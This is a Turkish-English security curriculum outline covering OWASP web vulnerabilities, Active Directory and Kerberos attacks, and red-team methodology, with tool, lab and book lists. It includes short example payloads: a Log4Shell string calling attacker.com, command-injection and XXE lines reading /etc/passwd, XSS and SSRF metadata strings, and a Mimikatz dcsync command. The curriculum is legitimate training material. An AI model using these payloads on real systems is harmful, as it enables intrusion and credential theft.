# BÖLÜM 4: SECURITY CORE + OFFENSIVE SECURITY
## Web Security · Active Directory · Red Teaming

---

# DOMAIN 9: WEB GÜVENLİĞİ

## MODULE 9.1 — OWASP Top 10 (2021) Detaylı

### Why It Matters
Web uygulaması güvenlik açıkları, kurumsal saldırıların birincil giriş noktasıdır. OWASP Top 10, hem saldırı hem de savunma perspektifi için zorunludur.

### Prerequisites
- Web teknolojileri (HTTP, Auth, Sessions), HTML/JS temelleri, SQL temelleri

### Topics & Subtopics

#### A01: Broken Access Control
- Vertical privilege escalation: düşük yetkili kullanıcı yüksek yetkili işlem yapıyor
- Horizontal privilege escalation: kullanıcı başka kullanıcının verisine erişiyor
- **IDOR (Insecure Direct Object Reference)**: `/api/user/123` → `/api/user/124`
- Forceful browsing: gizli URL'lere doğrudan erişim
- Directory traversal: `../../../etc/passwd`
- CORS misconfiguration: `Access-Control-Allow-Origin: *` + credentials
- JWT claim manipulation ile yetki atlama
- Mass assignment: JSON body'de admin=true göndermek
- HTTP method override: `X-HTTP-Method-Override`
- Mitigasyon: server-side authorization, deny by default, ABAC

#### A02: Cryptographic Failures
- Hassas veri şifrelenmemiş iletim: HTTP, FTP
- Zayıf şifreleme algoritmaları: MD5, SHA1, DES, RC4
- Hardcoded keys ve credentials
- ECB mode kullanımı
- Weak random number generation
- Plaintext password storage
- Missing HSTS
- Certificate validation bypass
- Mitigasyon: TLS 1.2+, AES-GCM, bcrypt/Argon2, secure key management

#### A03: Injection
- **SQL Injection** (detaylı: bkz. PROGRAMMING bölümü)
- **OS Command Injection**: `ping 8.8.8.8; cat /etc/passwd`
  - Blind command injection: time delay, out-of-band
  - Payload encoding, filter bypass
- **LDAP Injection**: `(&(uid=*)(userPassword=*))`
- **XPath Injection**
- **NoSQL Injection**: MongoDB: `{"$gt": ""}` 
- **Template Injection (SSTI)**: Jinja2: `{{7*7}}` → 49; Freemarker, Twig, Velocity
- **Log Injection**: Log4Shell (CVE-2021-44228) — `${jndi:ldap://attacker.com/x}`
- **Header Injection**: CRLF injection — HTTP Response Splitting

#### A04: Insecure Design
- Threat modeling eksikliği
- Business logic flaws:
  - Price manipulation: negatif miktar, integer overflow
  - Workflow bypass: adım atlama (ödeme yapmadan sipariş tamamlama)
  - Race conditions: aynı anda çift kullanım, double-spend
  - Time-of-check to time-of-use (TOCTOU)
  - Account enumeration: farklı hata mesajları
  - Mass registration abuse

#### A05: Security Misconfiguration
- Default credentials
- Directory listing açık
- Hata mesajlarında stack trace
- Gereksiz özellikler açık (debug mode, admin panel)
- Eski/güvensiz TLS versiyonları
- Missing security headers
- XML external entity (XXE): `<!ENTITY xxe SYSTEM "file:///etc/passwd">`
  - Blind XXE: out-of-band exfiltration
  - XXE via SVG, DOCX, XLSX upload

#### A06: Vulnerable and Outdated Components
- CVE database kullanımı
- Dependency scanning: npm audit, pip-audit, OWASP Dependency-Check, Snyk
- Software Bill of Materials (SBOM)
- Log4Shell, Spring4Shell örnek case study
- Third-party library supply chain risk

#### A07: Identification and Authentication Failures
- Credential stuffing
- Brute force: bypass teknikleri
- Weak password policy
- Missing MFA
- Session token entropy
- Session fixation
- Improper session invalidation (logout sonrası token geçerli)
- JWT güvenlik açıkları (bkz. Module 6.2)
- Password reset flaws: predictable token, no expiry, host header injection

#### A08: Software and Data Integrity Failures
- **Insecure Deserialization**:
  - Java serialization: ysoserial payloadları
  - PHP unserialize
  - Python pickle
  - .NET Binary Formatter
  - JSON deserialization (Jackson, Gson)
  - Detection: serialized object magic bytes
- **CI/CD pipeline attacks**: build server compromise, artifact tampering
- **Supply chain attacks**: SolarWinds, XZ Utils (CVE-2024-3094)

#### A09: Security Logging and Monitoring Failures
- Yetersiz log: ne loglanmalı?
- Log tampering: saldırganın log silmesi
- Centralized log yokluğu
- SIEM alert yokluğu
- Mean Time to Detect (MTTD) metrikleri

#### A10: Server-Side Request Forgery (SSRF)
- Temel: sunucu saldırganın seçtiği URL'e istek atıyor
- Internal network tarama: `http://192.168.1.1/admin`
- Cloud metadata: AWS `http://169.254.169.254/latest/meta-data/`
- Protocol smuggling: file://, gopher://, dict://
- Blind SSRF: out-of-band detection
- SSRF filter bypass: `http://[::ffff:169.254.169.254]`, decimal IP, URL shortener
- SSRF → RCE chain: internal services exploitation

---

## MODULE 9.2 — Ek Web Güvenlik Açıkları

### Topics & Subtopics

#### 9.2.1 XSS (Cross-Site Scripting)
- Reflected XSS: `?q=<script>alert(1)</script>`
- Stored XSS: veritabanında kalıcı payload
- DOM-based XSS: client-side JavaScript manipülasyonu
- XSS sinks ve sources
- Filter bypass: `<img src=x onerror=alert(1)>`, encoding, case variation
- CSP bypass: script gadgets, unsafe-inline, base-uri
- XSS → Account Takeover: cookie theft, credential phishing, keylogging
- BeEF (Browser Exploitation Framework)

#### 9.2.2 CSRF (Cross-Site Request Forgery)
- GET vs POST CSRF
- CSRF token mekanizması
- SameSite cookie: Strict, Lax, None
- Double-submit cookie pattern
- CSRF bypass: subdomain takeover, CORS misconfiguration

#### 9.2.3 Clickjacking
- iframe embedding
- X-Frame-Options: DENY, SAMEORIGIN
- CSP: frame-ancestors
- UI redressing

#### 9.2.4 Open Redirect
- `?redirect=https://evil.com`
- URL validation bypass
- Open redirect → phishing, OAuth token theft

#### 9.2.5 File Upload Vulnerabilities
- Extension filter bypass: double extension (.php.jpg), null byte
- Content-Type spoofing
- Magic byte manipulation
- Polyglot files (valid image + valid PHP)
- Web shell upload
- Path traversal in filename

#### 9.2.6 HTTP Request Smuggling
- CL.TE, TE.CL, TE.TE variants
- Frontend/backend desync
- Payload injection into other users' requests
- WAF bypass via smuggling

#### 9.2.7 Cache Poisoning
- Cache key manipulation
- Unkeyed headers: X-Forwarded-Host, X-Cache
- Web cache deception

#### 9.2.8 API Security (OWASP API Top 10)
- API1: Broken Object Level Authorization (BOLA/IDOR)
- API2: Broken Authentication
- API3: Broken Object Property Level Authorization (Mass Assignment, Excessive Data Exposure)
- API4: Unrestricted Resource Consumption (rate limiting)
- API5: Broken Function Level Authorization
- API6: Unrestricted Access to Sensitive Business Flows
- API7: Server-Side Request Forgery (API SSRF)
- API8: Security Misconfiguration
- API9: Improper Inventory Management (shadow APIs, deprecated)
- API10: Unsafe Consumption of APIs

### Recommended Tools
- Burp Suite (Community/Pro): intercepting proxy, scanner, repeater, intruder
- OWASP ZAP
- SQLmap: automated SQL injection
- Nikto: web server scanner
- Gobuster/Feroxbuster/FFUF: directory/file bruteforce
- WFuzz
- Amass, Subfinder: subdomain enumeration
- Nuclei: template-based scanner
- BeEF: XSS exploitation

### Recommended Labs
- PortSwigger Web Security Academy (ücretsiz, ZORUNLU)
- DVWA (Damn Vulnerable Web Application)
- bWAPP
- WebGoat (OWASP)
- HackTheBox Web challenges
- TryHackMe OWASP Top 10

### Recommended Books
- *The Web Application Hacker's Handbook* — Stuttard, Pinto
- *Real-World Bug Hunting* — Peter Yaworski
- *Bug Bounty Bootcamp* — Vickie Li
- *The Tangled Web* — Michal Zalewski

### Practical Projects
1. PortSwigger Academy: tüm OWASP Top 10 lablarını tamamla
2. DVWA'yı tüm seviyelerde çöz
3. Burp Suite ile bir CTF web challenge çöz
4. Python ile basit SQLi PoC scripti yaz
5. Kendi vulnerable web app'ini yaz ve çöz
6. Bug bounty programında report yaz (HackerOne, Bugcrowd)

---

# DOMAIN 10: ACTIVE DIRECTORY

## MODULE 10.1 — Active Directory Temelleri

### Why It Matters
Enterprise ortamların %90'ı Active Directory kullanır. Red team, threat hunting, malware analizi ve incident response için AD iç mimarisini derinlemesine anlamak zorunludur.

### Prerequisites
- Windows internals, Networking, Cryptography temelleri

### Topics & Subtopics

#### 10.1.1 AD Mimari Temelleri
- Domain, Tree, Forest kavramları
- Domain Controller (DC): FSMO rolleri
- Organizational Units (OU)
- AD partition yapısı: Schema, Configuration, Domain, Application
- AD database: ntds.dit dosyası
- SYSVOL paylaşımı
- Global Catalog
- Trust relationships: one-way, two-way, transitive, non-transitive, forest trust, external trust
- Functional levels: domain ve forest

#### 10.1.2 AD Nesneleri
- User objects: attributes, UPN, SAMAccountName
- Computer objects
- Group objects: Distribution vs Security groups
- Group scope: Domain Local, Global, Universal
- Organizational Units
- Group Policy Objects (GPO)
- Sites ve subnets
- Service Connection Points (SCP)
- Schema extensions

#### 10.1.3 LDAP
- LDAP protocol: port 389 (LDAP) / 636 (LDAPS)
- Distinguished Name (DN): CN=John,OU=Users,DC=corp,DC=local
- LDAP query syntax
- Bind types: anonymous, simple, SASL
- LDAP enumeration araçları: ldapsearch, ADExplorer, BloodHound, PowerView
- LDAP güvenlik açıkları: anonymous bind, cleartext credentials

#### 10.1.4 Kerberos Authentication
- Principals: KDC, TGS, Client, Service
- AS-REQ / AS-REP: TGT (Ticket Granting Ticket) alımı
- TGS-REQ / TGS-REP: Service Ticket alımı
- AP-REQ / AP-REP: service'e kimlik doğrulama
- Kerberos ticket yapısı: encryption key, PAC (Privilege Attribute Certificate)
- AES-256 (RC4 eskimekte)
- Kerberos saldırıları:
  - **Kerberoasting**: service account TGS talep et, offline crack
  - **AS-REP Roasting**: pre-auth devre dışı kullanıcılar
  - **Pass-the-Ticket**: TGT/TGS yeniden kullanımı
  - **Golden Ticket**: KRBTGT hash ile sahte TGT
  - **Silver Ticket**: service hash ile sahte TGS
  - **Overpass-the-Hash**: NTLM hash → Kerberos ticket
  - **Diamond Ticket**: PAC manipülasyonu
  - **Sapphire Ticket**: S4U2Self ile ticket

#### 10.1.5 NTLM Authentication
- LM hash (kırılmış) → NTLM hash → NTLMv2
- Net-NTLMv1, Net-NTLMv2 challenge-response
- Pass-the-Hash (PtH) saldırısı
- NTLM Relay: LLMNR/NBT-NS poisoning → NTLM capture → relay
  - Araçlar: Responder, ntlmrelayx
  - SMB Signing önemli
  - LDAP relay → DCSync, user creation
  - WebDAV relay
- PetitPotam / PrinterBug / DFSCoerce — NTLM coerce
- NTLM hash cracking: hashcat ile

---

## MODULE 10.2 — AD Enumeration ve Saldırıları

### Topics & Subtopics

#### 10.2.1 AD Enumeration
- **BloodHound / SharpHound**: AD graph analizi
  - Attack paths: shortest path to DA
  - ACL abuse paths
  - Kerberoastable accounts
  - AS-REP roastable accounts
  - High value targets
- **PowerView**: PowerShell AD enumeration
  - Get-NetUser, Get-NetGroup, Get-NetComputer
  - Find-LocalAdminAccess, Invoke-ShareFinder
  - Get-ObjectAcl, Find-InterestingDomainAcl
- **ADExplorer**: GUI tabanlı AD browsing
- **ldapdomaindump**: LDAP dump
- **Kerbrute**: user enumeration, password spraying
- **CrackMapExec (CME) / NetExec**: AD swiss army knife
- **impacket**: GetNPUsers, GetUserSPNs, secretsdump

#### 10.2.2 Credential Attacks
- Password spraying: lockout threshold'u aşmadan
- Credential stuffing AD karşı
- LSASS dump: Mimikatz, lsass.exe process dump, comsvcs.dll
- DPAPI secrets: Chrome passwords, certificate private keys
- LSA secrets: cached credentials, service account passwords
- SAM database dump
- NTDS.dit extraction: VSS, IFM, ntdsutil

#### 10.2.3 Lateral Movement
- Pass-the-Hash (SMB, WMI, PowerShell remoting)
- Pass-the-Ticket
- Overpass-the-Hash
- Remote command execution: PSExec, WMIexec, SMBexec, atexec
- PowerShell remoting: Invoke-Command, Enter-PSSession
- DCOM lateral movement
- RDP (credential theft, RDPHijack)
- SSH (Linux hybrid environments)
- Service/Task installation için lateral movement

#### 10.2.4 Privilege Escalation (AD)
- ACL abuse:
  - GenericAll → full control
  - GenericWrite → property modification
  - WriteOwner → ownership takeover
  - WriteDACL → ACL manipulation
  - AddMember → group ekleme
  - AllExtendedRights → DCSync, password reset
  - ForceChangePassword
- Group Policy abuse:
  - GPO misconfiguration: yazma yetkisi
  - GPO-linked local admin ekleme
- Trust abuse: intra-forest trust hopping
- AdminSDHolder: AdminCount=1 nesneler
- Protected Users group bypass

#### 10.2.5 Domain Dominance
- DCSync: Mimikatz "lsadump::dcsync"
- NTDS.dit dump
- Golden Ticket oluşturma (KRBTGT hash gerekli)
- Skeleton Key (domain controller memory injection)
- DCShadow: rogue DC simulation
- Admin-free persistence: WMI subscriptions, scheduled tasks, registry

#### 10.2.6 AD Persistence Mekanizmaları
- Golden Ticket (10 yıllık geçerlilik)
- Silver Ticket
- SID History injection
- AdminSDHolder modification
- Domain trust modification
- ACL tabanlı persistence: DCSync hakkı ekle
- GPO persistence
- DSRM password modification

---

## MODULE 10.3 — Group Policy

### Topics & Subtopics
- GPO hiyerarşisi: Local → Site → Domain → OU (LSDOU)
- GPO processing: Computer Configuration vs User Configuration
- GPO filtering: Security filtering, WMI filtering
- GPO link order ve inheritance
- Loopback processing
- GPO güvenlik yapılandırmaları: AppLocker, Firewall rules, audit policy, software restriction
- GPO saldırıları: yazma yetkisi olan GPO modifikasyonu, immediate task, registry modification

---

# DOMAIN 11: RED TEAMING

## MODULE 11.1 — Red Team Metodolojisi

### Why It Matters
Red team, kurumun gerçek bir saldırgana karşı direncini test eder. Savunma ekibini geliştirmek ve güvenlik açıklarını bulmak için sistematik saldırı simülasyonu yürütülür.

### Prerequisites
- Tüm offensive bölümler, AD, web güvenliği, networking, scripting

### Topics & Subtopics

#### 11.1.1 Red Team vs Penetration Test Farkı
| | Pentest | Red Team |
|---|---|---|
| Hedef | Güvenlik açıkları | Tespit vs. saldırı |
| Kapsam | Belirlenen sistemler | Tüm kurum |
| Süre | 1-4 hafta | 3-12+ ay |
| Farkındalık | Blue team bilir | Blue team bilmez |
| Metrik | Güvenlik açığı sayısı | Dwell time, detection rate |
| Odak | Teknik | Teknik + insan + süreç |

#### 11.1.2 Red Team Engagement Türleri
- **Full Red Team Exercise**: blind engagement, tüm taktikler
- **Assumed Breach**: "ihlal oldu" varsayımıyla başla
- **Objective-based**: spesifik hedef (data exfil, DC compromise)
- **Purple Team**: blue team katılımlı, eğitim odaklı
- **Tabletop Exercise**: masa başı simülasyon

#### 11.1.3 Red Team Planning
- Rules of Engagement (RoE) belgesi
- Scope tanımlama: in-scope / out-of-scope sistemler
- Target systems, data, objectives
- Emergency stop prosedürleri
- Legal belgeler: authorization letters, NDA
- Deconfliction: SOC ile acil iletişim hattı
- Persona oluşturma
- Infrastructure planning

#### 11.1.4 Adversary Emulation
- **MITRE ATT&CK** tabanlı TTP seçimi
- Threat actor profiling: belirli bir grubu taklit et
- TTP mapping
- **Atomic Red Team**: bireysel ATT&CK teknik testi
- **CALDERA**: otomatik adversary emulation
- **Cobalt Strike**: commercial C2 (kavramsal)
- **Havoc, Sliver, Mythic**: open-source C2 alternatifleri
- **VECTR**: red team yönetim platformu

---

## MODULE 11.2 — Enterprise Attack Lifecycle

### Topics & Subtopics

#### 11.2.1 Reconnaissance (ATT&CK TA0043)
- **Passive Recon:**
  - OSINT: WHOIS, DNS, Shodan, Censys, Netcraft
  - LinkedIn: çalışan isimleri, teknoloji stack
  - GitHub: leaked credentials, code, API keys
  - Google Dorks (Google Hacking Database)
  - theHarvester, recon-ng, Maltego
  - OSINT framework (osintframework.com)
  - Social media footprint
  - Job postings: teknoloji stack sızdırıyor
  - Pastebin/dark web araştırma

- **Active Recon:**
  - DNS enumeration: zone transfer, brute force, dnsx
  - Subdomain enumeration: Subfinder, Amass, Assetfinder
  - Port scanning: nmap, masscan
  - Web application fingerprinting
  - Email harvest
  - Certificate transparency: crt.sh

#### 11.2.2 Initial Access (ATT&CK TA0001)
- **Phishing:**
  - Spear phishing: hedefli email
  - Vishing (voice phishing)
  - Smishing (SMS)
  - Whaling: C-suite hedef
  - AiTM (Adversary-in-the-Middle): Evilginx2, Modlishka
  - HTML smuggling: malicious file browser'da render
  - Macro-enabled Office documents: VBA, XLSM
  - LNK payloads
  - ISO/VHD container bypass (mark-of-the-web bypass)
- **Exploitation:**
  - Public-facing application: web exploits (SQLi, SSRF, RCE)
  - VPN güvenlik açıkları: CVE history (Pulse Secure, Citrix, Fortinet)
  - RDP brute force
  - Password spraying (OWA, Office 365)
- **Supply chain**
- **Physical access**: USB drop, tailgating
- **Watering hole attack**

#### 11.2.3 Execution (ATT&CK TA0002)
- PowerShell execution
- WMI execution
- COM objects
- Scripting interpreters: Python, VBScript, JScript
- MSBuild, RegSvr32, Rundll32, InstallUtil (LOLBAS)
- Scheduled tasks
- Service execution

#### 11.2.4 Persistence (ATT&CK TA0003)
- Registry Run/RunOnce keys
- Scheduled Tasks
- Services
- Startup folder
- Boot/logon autostart
- DLL search order hijacking
- COM hijacking
- Account creation/manipulation
- Web shell
- Office/Outlook add-ins
- WMI event subscriptions

#### 11.2.5 Defense Evasion (ATT&CK TA0005)
- **Process injection:** DLL injection, process hollowing, APC injection, thread execution hijacking
- **AMSI bypass:** memory patching, obfuscation, reflection
- **EDR evasion:**
  - Unhook API calls (NTDLL unhooking)
  - Direct syscalls
  - Sleep obfuscation
  - Stack spoofing
  - Indirect syscalls
- **Signature evasion:** shellcode obfuscation, encryption, polymorphism
- **Timestomping:** file metadata değiştirme
- **Log clearing:** wevtutil, PowerShell log disable
- **Living-off-the-Land Binaries (LOLBAS):** certutil, mshta, wscript, bitsadmin
- **Trusted binary proxying**
- **Parent PID spoofing**
- **Token manipulation**

#### 11.2.6 Credential Access (ATT&CK TA0006)
- LSASS memory dump
- Credential vaults: Windows Credential Manager
- Browser credentials
- Kerberoasting / AS-REP Roasting
- NTLM relay
- Keylogging
- Screen capture
- Network sniffing (güvenilir erişimle)
- /etc/shadow (Linux)

#### 11.2.7 Discovery (ATT&CK TA0007)
- Network scanning
- AD enumeration (BloodHound)
- Process discovery: tasklist, ps
- File/directory enumeration
- Software discovery: installed apps, AV/EDR fingerprinting
- Permission groups discovery
- Remote system discovery

#### 11.2.8 Lateral Movement (ATT&CK TA0008)
- bkz. AD bölümü: PtH, PtT, PSExec, WMI, DCOM

#### 11.2.9 Collection (ATT&CK TA0009)
- Email collection: OWA, PST extraction
- File collection: sensitive documents, credentials
- Clipboard data
- Screenshots
- Audio/video recording (kavramsal)
- Data staged for exfil

#### 11.2.10 Exfiltration (ATT&CK TA0010)
- HTTPS to C2
- DNS tunneling: dnscat2, iodine
- ICMP tunneling
- Custom protocol
- Steganography
- Cloud storage abuse (Dropbox, OneDrive)
- Exfil size ve detection avoidance

#### 11.2.11 Command and Control (ATT&CK TA0011)
- C2 framework seçimi: Cobalt Strike, Havoc, Sliver, Mythic, Brute Ratel
- C2 communication patterns: HTTP/S beaconing, DNS, ICMP
- Sleep timers ve jitter: detection avoidance
- Malleable C2 profiles (Cobalt Strike)
- Domain fronting
- Redirectors: nginx, Apache mod_rewrite
- CDN fronting
- C2 infra OpSec

---

## MODULE 11.3 — Red Team OPSEC

### Topics & Subtopics
- Operational Security prensipleri
- Threat model for red team
- Infrastructure segregation
- Redirectors vs team server
- Domain selection: aged domains, categorized domains
- SSL certificates: LE vs custom CA
- Cloud infrastructure: burner accounts, pay-as-you-go
- VPS seçimi
- Attribution avoidance
- Forensic artifacts minimize etme
- Log politikaları
- Persona management
- Communication security

---

## MODULE 11.4 — Red Team Raporlama

### Topics & Subtopics
- Executive summary: business impact, non-technical
- Technical narrative: attack timeline
- Findings classification: Critical, High, Medium, Low, Informational
- ATT&CK TTP mapping tablosu
- Evidence: screenshots, pcap, logs
- Risk rating: CVSS, DREAD, custom
- Remediation recommendations: specific, prioritized
- Attack path visualization
- Lessons learned
- Debrief sunum yapısı

### Recommended Tools
- Cobalt Strike, Havoc, Sliver, Mythic, CALDERA
- Metasploit Framework
- BloodHound / SharpHound
- Mimikatz, Rubeus, CrackMapExec / NetExec, impacket
- Evilginx2, GoPhish (phishing sim)
- Responder, ntlmrelayx
- Havoc C2, Sliver
- VECTR (reporting)
- PowerSploit, PowerView, Nishang

### Recommended Books
- *The Hacker Playbook 3* — Peter Kim
- *Red Team Development and Operations* — Joe Vest, James Tubberville
- *Penetration Testing* — Georgia Weidman
- *Advanced Penetration Testing* — Wil Allsopp
- *Red Team: How to Succeed by Thinking Like the Enemy* — Micah Zenko

### Recommended Courses
- HTB CPTS (Certified Penetration Testing Specialist)
- TCM Security: Practical Ethical Hacking
- CRTO (Certified Red Team Operator) — Zero-Point Security
- CRTE (Certified Red Team Expert) — Altered Security
- Sektor7: Malware Development courses

### Practical Projects
1. HTB Pro Labs: RastaLabs, Offshore, Cybernetics
2. CRTO lab ortamında full red team engagement yap
3. BloodHound ile bir AD lab'ı analiz et, attack path bul
4. Cobalt Strike/Havoc ile C2 kur (lab ortamı)
5. AMSI bypass yazarak custom shellcode loader geliştir (lab)
6. Full red team raporu yaz (template kullan)
7. Atomic Red Team ile ATT&CK teknik testleri çalıştır

---

*→ Devam: [05_DEFENSIVE.md](./05_DEFENSIVE.md)*
